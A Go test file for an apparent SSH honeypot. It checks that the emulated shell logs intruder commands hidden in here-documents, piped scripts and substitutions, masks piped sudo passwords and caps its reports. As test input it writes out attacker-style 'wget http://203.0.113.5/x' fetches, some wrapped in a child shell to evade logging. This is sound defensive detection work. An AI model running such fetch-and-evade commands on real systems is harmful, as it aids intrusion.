// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"bytes"
	"fmt"
	"io"
	"log"
	"slices"
	"strings"
	"testing"
	"time"

	gossh "golang.org/x/crypto/ssh"
)

// onlyCommands are the command events among events.
func onlyCommands(events []shellEvent) (out []shellEvent) {
	for _, e := range events {
		if e.Event == "command" {
			out = append(out, e)
		}
	}
	return out
}

func commandTexts(events []shellEvent) (out []string) {
	for _, e := range onlyCommands(events) {
		out = append(out, fmt.Sprint(e.Detail["command"]))
	}
	return out
}

// The commands of a script a child shell reads from its standard input
// (a here-document, a pipe) are reported as the line's own are, after the
// line that started it: a comment long enough to fill the line's report
// hides nothing. Comments and empty lines are not reported.
func TestShellScriptLinesAreReported(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	comment := "#" + strings.Repeat("x", 519)
	for _, c := range []struct {
		name, script, input string
		pty                 bool
		want                []string
	}{
		{"the reviewer's case", "sh <<EOF\n" + comment + "\nwget http://203.0.113.5/x\nEOF", "", false,
			[]string{"", "wget http://203.0.113.5/x"}},
		{"at a prompt", "", "bash <<EOF\r" + comment + "\r\rwget http://203.0.113.5/x\rEOF\rexit\r", true,
			[]string{"", "wget http://203.0.113.5/x", "exit"}},
		{"piped", "printf 'id\\n\\n  # a note\\nwget http://203.0.113.5/y; uname\\n' | dash", "", false,
			[]string{"printf 'id\\n\\n  # a note\\nwget http://203.0.113.5/y; uname\\n' | dash", "id", "wget http://203.0.113.5/y", "uname"}},
		{"not a shell", "cat <<EOF\nwget http://203.0.113.5/z\nEOF", "", false,
			[]string{"cat <<EOF?wget http://203.0.113.5/z?EOF"}},
	} {
		env := testShellEnv(t, "alice")
		env.PTY = c.pty
		var events []shellEvent
		runShellIO(env, c.script, strings.NewReader(c.input), io.Discard, func(e shellEvent) { events = append(events, e) })
		cmds := onlyCommands(events)
		got := commandTexts(events)
		if len(got) != len(c.want) {
			t.Errorf("%s: commands %q, want %q", c.name, got, c.want)
			continue
		}
		for i, w := range c.want {
			if w != "" && got[i] != w {
				t.Errorf("%s: command %d is %q, want %q", c.name, i, got[i], w)
			}
		}
		if c.want[0] == "" {
			// The line that started the shell: cut, and marked so.
			if len(got[0]) != shellMaxLine || !strings.HasPrefix(got[0], "sh <<EOF?#") && !strings.HasPrefix(got[0], "bash <<EOF?#") || cmds[0].Detail["truncated"] != true {
				t.Errorf("%s: the line that started it: %d bytes, %+v", c.name, len(got[0]), cmds[0].Detail)
			}
			if via := cmds[1].Detail["via"]; via != "sh" && via != "bash" {
				t.Errorf("%s: via %v", c.name, via)
			}
		}
		for _, e := range events {
			if s, _ := e.Detail["command"].(string); strings.Contains(s, "#xxx") && e.Detail["seq"] != cmds[0].Detail["seq"] {
				t.Errorf("%s: a comment was reported: %+v", c.name, e.Detail)
			}
		}
	}

	// They are counted in the session's reports: at the 64th it ends.
	script := "sh <<EOF\n" + strings.Repeat("true\n", 60) + "EOF\n" + strings.Repeat("id\n", 10)
	out, _, _, events := runSplit(testShellEnv(t, "alice"), script, "")
	if n := len(onlyCommands(events)); n != shellMaxCommands || strings.Count(out, "uid=") != shellMaxCommands-61 {
		t.Errorf("%d commands reported, output %q", n, out)
	}
	if last := events[len(events)-1]; last.Event != "session_truncated" || last.Detail["reason"] != "reports" {
		t.Errorf("the last event: %s %+v", last.Event, last.Detail)
	}

	// A password a script line delivers is masked in that line, and in the
	// line that started the shell.
	_, _, _, events = runSplit(testShellEnv(t, "alice"), "sh <<EOF\necho Hs4-script | sudo -S id\nEOF", "")
	if got := commandTexts(events); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", []string{"sh <<EOF?echo ******** | sudo -S id?EOF", "echo ******** | sudo -S id"}) {
		t.Errorf("a password in a script: %q", got)
	}
	for _, e := range events {
		for k, v := range e.Detail {
			if strings.Contains(fmt.Sprint(v), "Hs4-script") && k != "password" {
				t.Errorf("the password in %s.%s", e.Event, k)
			}
		}
	}
}

// Twelve passwords a script delivers: none of them is left in the text of
// the line that started the shell, past the ninth included; each is in
// that line's password field, and in its own line's.
func TestShellScriptPasswordsAreAllMasked(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	var body []string
	for i := 1; i <= 12; i++ {
		body = append(body, fmt.Sprintf("echo Sc12-%02d | sudo -S -k id", i))
	}
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "sh <<EOF\n"+strings.Join(body, "\n")+"\nEOF", "")
	reported := 0
	for _, e := range events {
		for k, v := range e.Detail {
			if k == "password" {
				if e.Event == "sudo_password" {
					reported++
				}
				continue
			}
			if strings.Contains(fmt.Sprint(v), "Sc12-") {
				t.Errorf("a password in %s.%s: %v", e.Event, k, v)
			}
		}
	}
	first := onlyCommands(events)[0].Detail["password"]
	for i := 1; i <= 12; i++ {
		if !slices.Contains(strings.Split(fmt.Sprint(first), "\n"), fmt.Sprintf("Sc12-%02d", i)) {
			t.Errorf("Sc12-%02d is not in the password field of %q", i, onlyCommands(events)[0].Detail["command"])
		}
	}
	if reported != shellMaxSudoReports {
		t.Errorf("%d passwords reported", reported)
	}
}

// A here-document's body is reported head first, within the line's cap
// (truncated: true when cut), and with its delimiter only when that was
// read: one interrupted, cut at the bound or ended by the input is marked
// unterminated: true.
func TestShellHereDocumentReportsSayWhatIsMissing(t *testing.T) {
	long := strings.Repeat(strings.Repeat("y", 99)+"\n", 10)
	for _, c := range []struct {
		name, script, input string
		head                string
		truncated, open     bool
	}{
		{"whole", "cat <<EOF\nshort\nEOF", "", "cat <<EOF?short?EOF", false, false},
		{"long", "cat <<EOF\n" + long + "EOF", "", "cat <<EOF?" + strings.Repeat("y", 99), true, false},
		{"the input ends", "cat <<EOF\nshort", "", "cat <<EOF?short?", false, true},
		{"interrupted", "", "cat <<EOF\rshort\r\x03exit\r", "cat <<EOF?short?", false, true},
		{"at the bound", "cat <<EOF\n" + strings.Repeat("z\n", shellMaxHeredocLines+1) + "EOF", "", "cat <<EOF?" + strings.Repeat("z?", shellMaxHeredocLines), false, true},
	} {
		env := testShellEnv(t, "alice")
		env.PTY = c.script == ""
		var events []shellEvent
		runShellIO(env, c.script, strings.NewReader(c.input), io.Discard, func(e shellEvent) { events = append(events, e) })
		first := onlyCommands(events)[0]
		got := fmt.Sprint(first.Detail["command"])
		if !strings.HasPrefix(got, c.head) || c.head == "cat <<EOF?short?EOF" && got != c.head {
			t.Errorf("%s: %q", c.name, got)
		}
		if c.open && strings.HasSuffix(got, "EOF") {
			t.Errorf("%s: an unterminated body ends with its delimiter: %q", c.name, got)
		}
		if (first.Detail["truncated"] == true) != c.truncated || (first.Detail["unterminated"] == true) != c.open {
			t.Errorf("%s: %+v", c.name, first.Detail)
		}
		if c.truncated && len(got) != shellMaxLine {
			t.Errorf("%s: %d bytes", c.name, len(got))
		}
	}
}

// A password is masked in the command that delivered it, not in the rest
// of its line.
func TestShellMaskingStaysInTheDeliveringCommand(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "echo 198.51.100.7 | sudo -S id; wget http://198.51.100.7/x", "")
	cmds := onlyCommands(events)
	if got := commandTexts(events); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", []string{"echo ******** | sudo -S id", "wget http://198.51.100.7/x"}) {
		t.Fatalf("commands %q", got)
	}
	if cmds[0].Detail["masked"] != true || cmds[1].Detail["masked"] != nil {
		t.Errorf("masked: %v, %v", cmds[0].Detail["masked"], cmds[1].Detail["masked"])
	}
}

// Twelve passwords piped to sudo over SSH: each is masked in its command,
// whose event holds it in its password field; nine are also reported in
// sudo_password events. None is anywhere else, nor in a log line.
func TestShellTwelvePipedPasswordsNeverLeak(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	logged := &lockedLog{}
	prev := log.Writer()
	log.SetOutput(logged)
	t.Cleanup(func() { log.SetOutput(prev) })
	addr, triggers := sshShellServer(t)
	var script []string
	for i := 1; i <= 12; i++ {
		script = append(script, fmt.Sprintf("echo Pw12-%02d | sudo -S -k id", i))
	}
	cfg := sshTestClientConfig(nil, gossh.Password("x"))
	cfg.User = "alice"
	c, err := gossh.Dial("tcp", addr, cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	session, err := c.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	_, _ = session.CombinedOutput(strings.Join(script, "\n"))
	time.Sleep(100 * time.Millisecond)
	all := triggers.all()
	for i := 1; i <= 12; i++ {
		pw := fmt.Sprintf("Pw12-%02d", i)
		inSudo, inCommand, elsewhere := 0, 0, 0
		for _, tr := range all {
			for k, v := range tr.Detail {
				switch n := strings.Count(fmt.Sprint(v), pw); {
				case k == "password" && tr.Detail["event"] == "sudo_password":
					inSudo += n
				case k == "password" && tr.Detail["event"] == "command":
					inCommand += n
					if tr.Detail["masked"] != true || tr.Detail["command"] != "echo ******** | sudo -S -k id" {
						t.Errorf("%+v", tr.Detail)
					}
				default:
					elsewhere += n
				}
			}
		}
		want := 0
		if i <= shellMaxSudoReports {
			want = 1
		}
		if inSudo != want || inCommand != 1 {
			t.Errorf("%s: in %d sudo_password events and %d command events", pw, inSudo, inCommand)
		}
		if elsewhere != 0 {
			t.Errorf("%s: in %d other places", pw, elsewhere)
		}
		if strings.Contains(logged.String(), pw) {
			t.Errorf("%s: in the log", pw)
		}
	}
}

// A password typed at a prompt is on no command line: it masks nothing,
// not the command that asked for it (the password "sudo", typed at the
// prompt of "sudo -l"), nor the same text later.
func TestShellTypedPasswordMasksNothing(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	for _, c := range []struct{ input, pw, want string }{
		{"sudo -l\rwhoami\r\x03whoami; echo whoami\rexit\r", "whoami", "sudo -l|whoami|echo whoami|exit"},
		{"sudo -l\rsudo\r\x03echo sudo\rexit\r", "sudo", "sudo -l|echo sudo|exit"},
		{"su -\r-\recho -\rexit\r", "-", "su -|echo -|exit"},
	} {
		env := testShellEnv(t, "alice")
		env.PTY = true
		var events []shellEvent
		runShellIO(env, "", strings.NewReader(c.input), io.Discard, func(e shellEvent) { events = append(events, e) })
		typed := false
		for _, e := range events {
			if e.Event == "sudo_password" && e.Detail["password"] == c.pw {
				typed = true
			}
			if e.Detail["masked"] != nil || e.Event == "command" && e.Detail["password"] != nil || strings.Contains(fmt.Sprint(e.Detail["command"]), shellMask) {
				t.Errorf("%q: masked after a typed password: %+v", c.input, e.Detail)
			}
		}
		if got := commandTexts(events); strings.Join(got, "|") != c.want || !typed {
			t.Errorf("%q: commands %q, the password reported: %v", c.input, got, typed)
		}
	}
}

// A second Tab lists the first shellMaxListed candidates, sorted, and
// how many more there are: never all of them.
func TestShellTabListIsBounded(t *testing.T) {
	var echo bytes.Buffer
	l := newLineReader(strings.NewReader("c\t\t\r"), &echo, true)
	const total = 5000
	l.complete = func(word string, command bool) []string {
		out := make([]string, total)
		for i := range out {
			out[i] = fmt.Sprintf("c%04d", i)
		}
		return out
	}
	if _, err := l.ReadLine("$ ", false); err != nil {
		t.Fatal(err)
	}
	shown := echo.String()
	listing := shown[strings.Index(shown, "\r\n")+2 : strings.LastIndex(shown, "$ ")]
	names := strings.Fields(strings.ReplaceAll(listing, fmt.Sprintf("(%d more)", total-shellMaxListed), ""))
	slices.Sort(names) // listed down the columns
	if len(names) != shellMaxListed || names[0] != "c0000" || names[len(names)-1] != fmt.Sprintf("c%04d", shellMaxListed-1) {
		t.Errorf("%d names listed: %q", len(names), names)
	}
	if !strings.Contains(listing, fmt.Sprintf("(%d more)\r\n", total-shellMaxListed)) {
		t.Errorf("no count of the rest: %q", listing)
	}
	if len(shown) > shellMaxKeyEcho+64 {
		t.Errorf("%d bytes echoed", len(shown))
	}
	// At a session's prompt: all the directory's names are candidates,
	// sorted, and the list shows the first.
	env := testShellEnv(t, "alice")
	all := env.completions("/proc/", false)
	if len(all) <= shellMaxListed {
		t.Fatalf("/proc/ has %d candidates", len(all))
	}
	for i := 1; i < len(all); i++ {
		if all[i-1] >= all[i] {
			t.Fatalf("not sorted at %d: %q, %q", i, all[i-1], all[i])
		}
	}
}

// Cleaning makes no report longer than its text, so a line (at most
// shellMaxLine bytes) is never cut: what bash -c's text or a substitution
// runs is in its line's report. What can still be cut is a command a
// child shell reads from a script on its standard input, written by the
// line (a variable's value, a file); and a line's report with its
// here-documents' bodies. The commands such a cut command runs (a group,
// bash -c's text, a substitution) are reported as their own, with via.
// A short one is reported once, as its line.
func TestShellCutLinesReportWhatTheyRun(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	junk := strings.Repeat("\xff", 200)
	wget := "wget http://203.0.113.5/x"
	for _, script := range []string{
		"bash -c 'true " + junk + "; " + wget + "'",
		"sh -c 'true " + junk + "; " + wget + "'",
		"dash -c 'true " + junk + "; " + wget + "'",
		"echo $(true " + junk + "; " + wget + ")",
		"echo `true " + junk + "; " + wget + "`",
	} {
		_, _, _, events := runSplit(testShellEnv(t, "alice"), script, "")
		cmds := onlyCommands(events)
		if len(cmds) != 1 || !strings.Contains(fmt.Sprint(cmds[0].Detail["command"]), wget) || cmds[0].Detail["truncated"] != nil {
			t.Errorf("%.12q: %+v", script, cmds)
		}
	}
	// A group a piped script runs, its line longer than a line can be
	// (echo writes at most one line's worth: three writes make it).
	a := strings.Repeat("x", 300)
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "A="+a+"; B=203.0.113.5; { echo -n \"{ true $A\"; echo -n \" $A\"; echo \"; wget http://$B/x; }\"; } | sh", "")
	cmds := onlyCommands(events)
	got := commandTexts(events)
	if len(got) != 6 || cmds[3].Detail["truncated"] != true || cmds[3].Detail["via"] != "sh" || !strings.HasPrefix(got[4], "true x") || cmds[4].Detail["via"] != "sh" ||
		got[5] != wget || cmds[5].Detail["via"] != "sh" || fmt.Sprint(cmds[5].Detail["targets"]) != "[http://203.0.113.5/x]" {
		t.Errorf("a long group: %q, %+v", got, cmds)
	}
	// Not cut: one report each, as typed.
	_, _, _, events = runSplit(testShellEnv(t, "alice"), "bash -c 'id; uname'\necho $(whoami)\nsh <<EOF\nid\nEOF", "")
	want := []string{"bash -c 'id; uname'", "echo $(whoami)", "sh <<EOF?id?EOF", "id"}
	if got := commandTexts(events); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", want) {
		t.Errorf("short ones: %q, want %q", got, want)
	}
}
